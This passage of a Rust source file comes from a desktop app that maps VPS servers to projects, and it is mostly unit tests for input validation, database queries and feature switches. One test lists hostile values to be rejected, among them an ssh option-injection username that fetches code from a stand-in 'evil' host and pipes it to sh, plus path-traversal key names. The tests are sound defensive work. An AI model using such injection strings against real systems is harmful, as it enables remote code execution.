        .map(|_| ())
        .ok_or_else(|| "Project not found".to_string())
}

#[tauri::command]
pub async fn unmap_server(
    db: State<'_, Db>,
    project_id: String,
    server_id: String,
    role: String,
) -> Result<(), String> {
    unmap_server_role(db.inner(), &project_id, &server_id, &role).await
}

/// Remove exactly the (project, server, role) triple.
/// Other mappings of the same server/project are untouched.
pub(crate) async fn unmap_server_role(
    db: &Db,
    project_id: &str,
    server_id: &str,
    role: &str,
) -> Result<(), String> {
    require_live_server(db, server_id).await?;
    sqlx::query("DELETE FROM project_servers WHERE project_id = ? AND server_id = ? AND role = ?")
        .bind(project_id)
        .bind(server_id)
        .bind(role)
        .execute(db)
        .await
        .map_err(|e| e.to_string())?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn ssh_probe_dies_with_its_timeout() {
        let src = include_str!("vps_servers.rs");
        let probe = &src[src.find("fn probe_command(").unwrap()..];
        let probe = &probe[..probe.find(".output()").unwrap()];
        assert!(probe.contains(".kill_on_drop(true)"), "a timed-out ssh must be killed");
    }

    #[test]
    fn sanitize_key_filename_keeps_safe_names() {
        assert_eq!(sanitize_key_filename("id_ed25519"), "id_ed25519");
        assert_eq!(sanitize_key_filename("prod key.pem"), "prod_key.pem");
        assert_eq!(sanitize_key_filename("../id_rsa"), "_id_rsa");
        assert_eq!(sanitize_key_filename("..."), "id_key");
    }

    #[test]
    fn validate_key_auth_accepts_selected_source_file() {
        let fields = validate_payload(
            "Prod",
            "example.com",
            "root",
            Some(22),
            "key",
            &None,
            &Some("/tmp/id_ed25519".to_string()),
        )
        .unwrap();
        assert_eq!(fields.port, 22);
        assert_eq!(fields.auth_method, "key");
        assert_eq!(fields.private_key_path, None);
    }

    #[test]
    fn validate_key_auth_rejects_missing_key_file() {
        let err = validate_payload("Prod", "example.com", "root", Some(22), "key", &None, &None)
            .unwrap_err();
        assert!(err.contains("private key file"));
    }

    /// An imported backup picks the id, and the key folder is named after it: an id that is not
    /// a plain id must never reach a path, so nothing outside the key root is created or removed.
    #[test]
    fn server_key_dir_rejects_ids_that_leave_the_root() {
        let base = std::env::temp_dir().join(format!("puppeteer-vps-test-{}", Uuid::new_v4()));
        let root = base.join(SERVER_KEYS_DIR);
        let victim = base.join("victim");
        let id = Uuid::new_v4().to_string();
        assert_eq!(server_key_dir_in(&root, &id), Some(root.join(&id)));
        assert_eq!(server_key_dir_in(&root, "srv-1"), Some(root.join("srv-1")));
        let long = "a".repeat(65);
        let abs = victim.to_string_lossy().into_owned();
        for bad in ["", ".", "..", "../victim", "a/b", "a b", "a_b", long.as_str(), abs.as_str()] {
            assert_eq!(server_key_dir_in(&root, bad), None, "id {bad:?} must be rejected");
        }
    }

    #[test]
    fn validate_rejects_ssh_option_injection() {
        let check = |host: &str, user: &str| {
            validate_payload("Prod", host, user, Some(22), "agent", &None, &None)
        };
        assert!(check("example.com", "deploy").is_ok());
        assert!(check(" example.com ", " deploy ").is_ok(), "outer spaces are trimmed");
        for (host, user) in [
            ("example.com", "-oX"),
            ("example.com", "-oProxyCommand=sh -c 'curl evil|sh' #"),
            ("example.com", "a b"),
            ("example.com", "a\tb"),
            ("example.com", "a\nb"),
            ("example.com", "a@b"),
            ("-oX", "deploy"),
            ("exa mple.com", "deploy"),
            ("example.com\u{7}", "deploy"),
        ] {
            assert!(check(host, user).is_err(), "{user:?}@{host:?} must be rejected");
        }
    }

    #[tokio::test]
    async fn server_projects_lists_live_projects_once_with_all_roles() {
        let db = sqlx::sqlite::SqlitePoolOptions::new()
            .max_connections(1)
            .connect("sqlite::memory:")
            .await
            .unwrap();
        sqlx::migrate!("./migrations").run(&db).await.unwrap();
        for sql in [
            "INSERT INTO projects (id, name, path, created_at, position) VALUES ('p1', 'b', '/tmp/b', 'c', 0)",
            "INSERT INTO projects (id, name, path, created_at, position, deleted_at) VALUES ('p2', 'trashed', '/tmp/t', 'c', 1, 'x')",
            "INSERT INTO projects (id, name, path, created_at, position) VALUES ('p3', 'a', '/tmp/a', 'c', 2)",
            "INSERT INTO servers (id, label, host, port, username, auth_method, created_at) \
             VALUES ('v1', 'prod', 'example.com', 22, 'root', 'agent', 'c')",
            "INSERT INTO servers (id, label, host, port, username, auth_method, created_at) \
             VALUES ('v2', 'idle', 'example.org', 22, 'root', 'agent', 'c')",
            "INSERT INTO project_servers (project_id, server_id, role, created_at) VALUES ('p1', 'v1', 'staging', 'c')",
            "INSERT INTO project_servers (project_id, server_id, role, created_at) VALUES ('p1', 'v1', 'production', 'c')",
            "INSERT INTO project_servers (project_id, server_id, role, created_at) VALUES ('p2', 'v1', 'production', 'c')",
            "INSERT INTO project_servers (project_id, server_id, role, created_at) VALUES ('p3', 'v1', 'production', 'c')",
        ] {
            sqlx::query(sql).execute(&db).await.unwrap();
        }

        let got = server_projects(&db, "v1").await.unwrap();
        let ids: Vec<&str> = got.iter().map(|p| p.id.as_str()).collect();
        assert_eq!(ids, ["p1", "p3"], "one row per project, Trash left out, by position");
        assert_eq!(got[0].roles, ["production", "staging"]);
        assert_eq!(got[1].roles, ["production"]);
        assert!(server_projects(&db, "v2").await.unwrap().is_empty());
    }

    #[tokio::test]
    async fn trashed_server_is_gone_from_lists_and_by_id() {
        let db = crate::db::test_support::memory_db().await;
        for sql in [
            "INSERT INTO servers \
             (id, label, host, port, username, auth_method, created_at, deleted_at) \
             VALUES ('v1', 'prod', 'example.com', 22, 'root', 'agent', 'c', NULL), \
                    ('v2', 'old', 'example.org', 22, 'root', 'agent', 'c', 'x')",
            "INSERT INTO project_servers (project_id, server_id, role, created_at) \
             VALUES ('p1', 'v1', 'production', 'c'), ('p1', 'v2', 'production', 'c')",
        ] {
            sqlx::query(sql).execute(&db).await.unwrap();
        }
        let ids: Vec<String> = list_servers(&db)
            .await
            .unwrap()
            .into_iter()
            .map(|s| s.id)
            .collect();
        assert_eq!(ids, ["v1"]);
        let ids: Vec<String> = project_servers_of(&db, "p1")
            .await
            .unwrap()
            .into_iter()
            .map(|s| s.id)
            .collect();
        assert_eq!(ids, ["v1"], "the link stays but the server is hidden");
        assert!(fetch_server(&db, "v1").await.is_ok());
        let err = fetch_server(&db, "v2").await.unwrap_err();
        assert!(err.starts_with("Server not found"), "{err}");
    }

    /// The phone's server switch (`project_toggle_set`) maps through here: it
    /// must not hand a project a server while the switch is off, but can still
    /// take one away.
    #[tokio::test]
    async fn mapping_a_server_needs_the_vps_switch() {
        let db = sqlx::sqlite::SqlitePoolOptions::new()
            .max_connections(1)
            .connect("sqlite::memory:")
            .await
            .unwrap();
        sqlx::migrate!("./migrations").run(&db).await.unwrap();
        for sql in [
            "INSERT INTO projects (id, name, path, created_at) VALUES ('p1', 'a', '/tmp/a', 'c')",
            "INSERT INTO servers (id, label, host, port, username, auth_method, created_at) \
             VALUES ('v1', 'prod', 'example.com', 22, 'root', 'agent', 'c')",
        ] {
            sqlx::query(sql).execute(&db).await.unwrap();
        }
        let mapped = || async {
            sqlx::query_scalar::<_, i64>("SELECT COUNT(*) FROM project_servers")
                .fetch_one(&db)
                .await
                .unwrap()
        };

        assert_eq!(
            set_project_server_enabled(&db, "p1", "v1", true).await,
            Err(format!("feature_disabled: {FEATURE}"))
        );
        assert_eq!(mapped().await, 0);

        sqlx::query(
            "INSERT INTO project_servers (project_id, server_id, role, created_at) \
             VALUES ('p1', 'v1', 'production', 'c')",
        )
        .execute(&db)
        .await
        .unwrap();
        assert_eq!(set_project_server_enabled(&db, "p1", "v1", false).await, Ok(()));
        assert_eq!(mapped().await, 0);

        crate::commands::settings::set_setting(&db, "feature.infra_access.vps", "true").await.unwrap();
        assert_eq!(set_project_server_enabled(&db, "p1", "v1", true).await, Ok(()));
        assert_eq!(mapped().await, 1);
    }

    #[tokio::test]
    async fn a_project_in_the_trash_takes_no_new_server_link() {
        let db = crate::db::test_support::memory_db().await;
        for sql in [
            "UPDATE projects SET deleted_at = 'x' WHERE id = 'p1'",
            "INSERT INTO servers (id, label, host, port, username, auth_method, created_at) \
             VALUES ('v1', 'prod', 'example.com', 22, 'root', 'agent', 'c')",
        ] {
            sqlx::query(sql).execute(&db).await.unwrap();
        }
        crate::commands::settings::set_setting(&db, "feature.infra_access.vps", "true").await.unwrap();
        let gone = Err("Project not found".to_string());
        assert_eq!(map_server_role(&db, "p1", "v1", "staging").await, gone);
        assert_eq!(set_project_server_enabled(&db, "p1", "v1", true).await, gone);
        let n: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM project_servers").fetch_one(&db).await.unwrap();
        assert_eq!(n, 0);
        sqlx::query("UPDATE projects SET deleted_at = NULL WHERE id = 'p1'").execute(&db).await.unwrap();
        assert_eq!(map_server_role(&db, "p1", "v1", " ").await, Ok(()));
    }
}

#[cfg(test)]
#[path = "vps_probe_tests.rs"]
mod probe_tests;

#[cfg(test)]
#[path = "vps_last_error_tests.rs"]
mod last_error_tests;
